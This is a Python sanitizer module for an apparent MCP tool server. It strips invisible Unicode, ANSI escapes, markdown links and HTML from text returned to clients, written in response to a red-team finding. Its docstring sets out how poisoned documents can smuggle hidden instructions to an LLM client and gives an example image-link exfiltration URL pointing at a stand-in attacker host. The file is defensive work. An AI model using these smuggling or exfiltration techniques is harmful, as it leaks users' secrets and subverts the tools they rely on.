"""Output-boundary sanitizer for the MCP tool surface (red-team finding F3).

**Why this exists.** The MCP tools return text that originated in *ingested documents* — untrusted
content an attacker may have planted (a "poisoned" source). stoa's own tool surface is closed-world
(there is deliberately NO fetch / outbound tool — that is the *primary* mitigation, and it holds:
stoa itself can never be the exfiltration leg). This module is **defense-in-depth** for the residual
risk that a *client* consuming our output does something dangerous with it:

- A client that auto-renders returned markdown/HTML would issue a GET when it displays an image
  reference (``![](http://attacker/?leak=SECRET)`` or ``<img src=…>``, ``<iframe>``, a CSS
  ``url()`` in ``<style>``, a ``<meta refresh>``, …) — a silent-exfiltration channel.
- ANSI escape sequences — and lone C0 control chars like backspace (0x08) / carriage return
  (0x0D) — can spoof/overwrite terminal output, showing a human a *different* string than is
  stored (misleading a human operator).
- Invisible / zero-width / format / variation-selector / Unicode-tag characters are an ASCII-
  smuggling channel: instructions invisible to a human but read by an LLM — the cross-server
  "trifecta" that could weaponise the *client's* other MCP tools.

**Design: robust categories, not a variant list.** This was hardened after a red-team re-attack that
found reference-style-markdown, variation-selector, and non-``<img>`` auto-fetch-HTML bypasses of the
first (regex-per-variant) cut. Whack-a-mole loses, so each vector is neutralised by *category*:

- **Invisibles** — strip the entire Unicode **``Cf`` (Format)** category (bidi controls, joiners,
  invisible math operators, BOM, soft hyphen, the Tags block, …) **plus** the non-``Cf`` invisible
  ranges that ``Cf`` misses: **variation selectors** U+FE00–FE0F and U+E0100–E01EF (category ``Mn``)
  and the **blank filler** letters U+115F/U+1160/U+3164/U+FFA0 (category ``Lo``). The kill-set is
  computed once at import from ``unicodedata``, so new ``Cf`` code points in future Unicode versions
  are covered automatically.
- **Markdown** — defang inline images/links (any URL form: bare, ``<…>``-wrapped, titled, and
  bracket-nested alt), reference-style *uses* (``![t][r]`` / ``[t][r]`` / collapsed / shortcut), and
  reference *definition* lines (``[label]: url``) — collapse to the visible text, drop every URL.
- **HTML** — this is a plain-text surface, not a rich-HTML one, so we do not try to allowlist "safe"
  tags: drop ``<script>``/``<style>`` blocks *including their content* (which carries URLs), strip
  **all** remaining tags (removing attributes/URLs, keeping any inner text such as anchor text), then
  escape any residual lone ``<``/``>`` so no fragment can reconstitute a live tag.

**Tradeoffs (documented, deliberate):**
- Stripping **all variation selectors** removes VS-16 (U+FE0F), which some emoji use to request the
  colourful "emoji presentation." On a *rich display* that would flatten a few emoji to their B&W
  text form. VS is a live smuggling channel, and this is the MCP **text** surface (an agent's tool
  output, not a rendered document), so stripping all VS is the safer default and the emoji-cosmetic
  cost is acceptable.
- Stripping tags rather than allowlisting means a legitimate ``<https://x>`` autolink or a rare
  ``<tag-shaped>`` prose span loses its brackets/markup; residual lone ``<``/``>`` (e.g. ``a < b``)
  are escaped to ``&lt;``/``&gt;`` so they stay readable and inert. For an answer surface this is the
  right call — a returned answer should not contain live HTML anyway.

Legitimate prose, markdown formatting (``**bold**``, ``#`` headers, lists, ``code``), and citation
markers (``[1]``) survive readably. Keep this pure and centralised: ``sanitize_text`` is the single
chokepoint the tools call on every free-text field they return. **This fix will be re-attacked** —
prefer widening a category over adding a special case.
"""

from __future__ import annotations

import re
import sys
import unicodedata

__all__ = ["sanitize_text"]


# --- invisible / format / smuggling code points (category-based) -----------------------------
# Built once at import. The whole Cf (Format) class + the non-Cf invisibles it misses.
def _build_invisible_pattern() -> "re.Pattern[str]":
    codepoints: set[int] = set()
    # Entire Cf (Format) category — bidi, joiners, invisible math, BOM, soft hyphen, Tags block, …
    # Cf is sparse and, through current Unicode, lives entirely below U+E0080 (the Tags block ends
    # at U+E007F). Bound the scan there (fast, ~tens of ms at import) rather than scanning all 1.1M
    # code points; still category-derived, so new Cf additions in this range are covered for free.
    _CF_SCAN_LIMIT = 0xE1000
    for cp in range(min(_CF_SCAN_LIMIT, sys.maxunicode + 1)):
        if unicodedata.category(chr(cp)) == "Cf":
            codepoints.add(cp)
    # Variation selectors (category Mn, so NOT caught by Cf) — a documented smuggling channel.
    codepoints.update(range(0xFE00, 0xFE0F + 1))       # VS1–VS16 (incl. VS-16 emoji presentation)
    codepoints.update(range(0xE0100, 0xE01EF + 1))     # VS17–VS256 supplement
    # Blank filler letters (category Lo) — render as whitespace, used to obfuscate/smuggle.
    codepoints.update({0x115F, 0x1160, 0x3164, 0xFFA0})
    # Belt-and-suspenders: the Tags block (Cf, so already included) — keep explicit for clarity.
    codepoints.update(range(0xE0000, 0xE007F + 1))
    # Build a compact character-class from contiguous ranges.
    ordered = sorted(codepoints)
    parts: list[str] = []
    start = prev = ordered[0]
    for cp in ordered[1:]:
        if cp == prev + 1:
            prev = cp
            continue
        parts.append(re.escape(chr(start)) if start == prev
                     else f"{re.escape(chr(start))}-{re.escape(chr(prev))}")
        start = prev = cp
    parts.append(re.escape(chr(start)) if start == prev
                 else f"{re.escape(chr(start))}-{re.escape(chr(prev))}")
    return re.compile("[" + "".join(parts) + "]")


_INVISIBLE_RE = _build_invisible_pattern()


# --- ANSI / terminal escape sequences --------------------------------------------------------
# OSC (Operating System Command): ESC ] … or the 8-bit C1 OSC (\x9d) … terminated by BEL (\x07) or
# ST (ESC \). Covers OSC-8 hyperlinks. Run before the generic CSI/lone-ESC strip so the whole OSC
# payload (URL + terminator) goes as one unit.
_ANSI_OSC_RE = re.compile(r"(?:\x1b\]|\x9d)[^\x07\x1b\x9c]*(?:\x07|\x1b\\|\x9c)")
# CSI (Control Sequence Introducer): ESC [ … or the 8-bit C1 CSI (\x9b) … final-byte 0x40–0x7E
# (colours, cursor moves, …). Both the 7-bit (ESC-[) and 8-bit (single 0x9B byte) forms.
_ANSI_CSI_RE = re.compile(r"(?:\x1b\[|\x9b)[0-9;?]*[ -/]*[@-~]")
# Any other 2-char ESC form, a lone ESC / stray BEL, or a stray C1 control byte (0x80–0x9F).
_ANSI_OTHER_RE = re.compile(r"\x1b[@-Z\\-_]?|[\x07\x80-\x9f]")

# C0 control characters (0x00–0x1F) + DEL (0x7F), EXCEPT legitimate whitespace \t and \n. A lone
# backspace (0x08) or carriage return (0x0D) lets a terminal client OVERWRITE what a human sees
# (display a different string than is stored) — the same human-deception class the ANSI strip exists
# to prevent, reachable from a poisoned title/claim/answer. CR is handled by CRLF→LF normalization
# first (below), so this class then covers any *lone* CR too. We keep \t (tab) and \n (newline) —
# legitimate structure/whitespace. (ESC 0x1B is already consumed by the ANSI passes above.)
_C0_CONTROL_RE = re.compile(r"[\x00-\x08\x0b-\x1f\x7f]")


# --- markdown image / link defanging ---------------------------------------------------------
# Inline form ``[label](target)`` / ``![label](target)``. The label may itself contain balanced
# brackets (``![a[b]c](url)``); the target may be ``<…>``-wrapped, carry a "title", and contain ONE
# level of balanced parens (``…/x(1)`` — CommonMark permits this; Wikipedia URLs use it). We keep the
# visible label and drop the whole ``(target)`` — the only auto-fetchable part.
#   label:  \[ (?:[^\[\]] | \[[^\[\]]*\])* \]   → chars or ONE level of nested [..]
#   target: \( (?:[^()] | \([^()]*\))* \)       → up to the matching close paren, one nested level
_MD_INLINE_RE = re.compile(r"!?\[((?:[^\[\]]|\[[^\[\]]*\])*)\]\((?:[^()]|\([^()]*\))*\)")
# Reference-style *use*: ``![label][ref]`` / ``[label][ref]`` / collapsed ``[label][]``.
_MD_REF_USE_RE = re.compile(r"!?\[((?:[^\[\]]|\[[^\[\]]*\])*)\]\[[^\[\]]*\]")
# Reference *definition* line: ``   [label]: url "optional title"`` — strip the whole line's URL/def,
# keeping nothing (definitions have no visible text). Anchored per-line.
_MD_REF_DEF_RE = re.compile(r"(?m)^[ \t]*\[[^\[\]]+\]:[ \t]*\S.*$")
# Residual openers our structured passes may have left (pathological nesting): the ``](`` link-render
# adjacency, and a residual image ``!`` before ``[``. Defang the *trigger*, not the whole construct.
_MD_RESIDUAL_LINK_RE = re.compile(r"\]\(")
_MD_RESIDUAL_IMG_RE = re.compile(r"!(?=\[)")


# --- HTML neutralisation ---------------------------------------------------------------------
# 1. Drop <script>/<style> blocks INCLUDING their content (CSS/JS carries url()/src, never visible
#    text). Tolerate a missing close tag by also matching an unterminated block to end-of-string.
_HTML_SCRIPT_STYLE_RE = re.compile(
    r"<\s*(script|style)\b[^>]*>.*?(?:<\s*/\s*\1\s*>|$)", re.IGNORECASE | re.DOTALL)
# 2. Any remaining tag (open/close/self-closing). Requires the char after '<' (or '</') to be an
#    ASCII letter so ordinary ``a < b`` math is NOT mistaken for a tag; strips attributes/URLs,
#    keeps inner text (e.g. anchor text) since we only remove the ``<…>`` markup itself.
_HTML_TAG_RE = re.compile(r"<\s*/?\s*[a-zA-Z][^<>]*>")
# 3. HTML comments (can wrap conditional/actively-fetching content on some renderers).
_HTML_COMMENT_RE = re.compile(r"<!--.*?-->", re.DOTALL)


def _neutralise_html(s: str) -> str:
    s = _HTML_COMMENT_RE.sub("", s)
    s = _HTML_SCRIPT_STYLE_RE.sub("", s)
    s = _HTML_TAG_RE.sub("", s)
    # Escape any residual lone angle brackets so no fragment can reconstitute a live tag, while
    # staying readable (``5 < 10`` -> ``5 &lt; 10``). We deliberately do NOT escape ``&`` — a lone
    # ``&`` can't open a tag (so it's no exfil risk) and escaping it would mangle ordinary prose
    # (``R&D``, ``AT&T``). This also keeps the pass idempotent: a re-run sees ``&lt;`` (no ``<``).
    s = s.replace("<", "&lt;").replace(">", "&gt;")
    return s


def sanitize_text(s: str | None) -> str:
    """Neutralise exfiltration/injection vectors in one free-text field returned to an MCP client.

    Idempotent and pure. Order matters:
      1. Strip invisible/format/VS/tag chars FIRST — otherwise a smuggled char could split a token
         and slip a markdown/HTML construct past the later passes.
      2. Strip ANSI (OSC as a unit, then CSI, then leftovers); normalize CRLF→LF; strip C0
         controls + DEL except \\t/\\n (backspace/CR overwrite-spoofing).
      3. Defang markdown: reference *definitions* (drop URL lines), then reference *uses*, then
         inline images/links — each collapses to the visible label, dropping every URL.
      4. Neutralise HTML: drop <script>/<style> (with content) + comments, strip all tags, escape
         residual angle brackets.

    Returns ``""`` for ``None``/empty input. Legitimate markdown formatting and citation markers
    survive; see the module docstring for the (deliberate) VS-16 and tag-stripping tradeoffs.
    """
    if not s:
        return ""

    # 1. Invisible / format / variation-selector / tag / filler characters.
    s = _INVISIBLE_RE.sub("", s)

    # 2. ANSI / terminal escapes, then C0 controls (normalize CRLF→LF first so line structure
    #    survives, then strip every C0 control + DEL except \t/\n — kills backspace/CR overwrite
    #    spoofing, the same human-deception class as ANSI).
    s = _ANSI_OSC_RE.sub("", s)
    s = _ANSI_CSI_RE.sub("", s)
    s = _ANSI_OTHER_RE.sub("", s)
    s = s.replace("\r\n", "\n")
    s = _C0_CONTROL_RE.sub("", s)

    # 3. Markdown link/image: definitions (whole line) first, then collapse uses + inline forms to a
    #    FIXED POINT — a linked image ``[![img](u1)](u2)`` unwraps in layers, so one pass isn't
    #    enough; iterate until stable (bounded, since each pass strictly shrinks a matched construct).
    s = _MD_REF_DEF_RE.sub("", s)
    for _ in range(8):  # generous bound; nesting this deep is pathological
        prev = s
        s = _MD_REF_USE_RE.sub(r"\1", s)
        s = _MD_INLINE_RE.sub(r"\1", s)
        if s == prev:
            break
    # Belt-and-suspenders (category defense): any residual link/image *opener* our structured passes
    # couldn't fully parse (e.g. a URL with doubly-nested parens) must still not render. CommonMark
    # needs ``]`` immediately followed by ``(`` for an inline link, and ``![`` for an image — so
    # break the ``](`` adjacency (insert a space) and drop a residual image ``!``. This defangs the
    # *render trigger* regardless of what URL text remains, without mangling ordinary prose.
    s = _MD_RESIDUAL_LINK_RE.sub("] (", s)
    s = _MD_RESIDUAL_IMG_RE.sub("[", s)

    # 4. HTML: scripts/styles/comments dropped, tags stripped, residual angle brackets escaped.
    s = _neutralise_html(s)

    return s
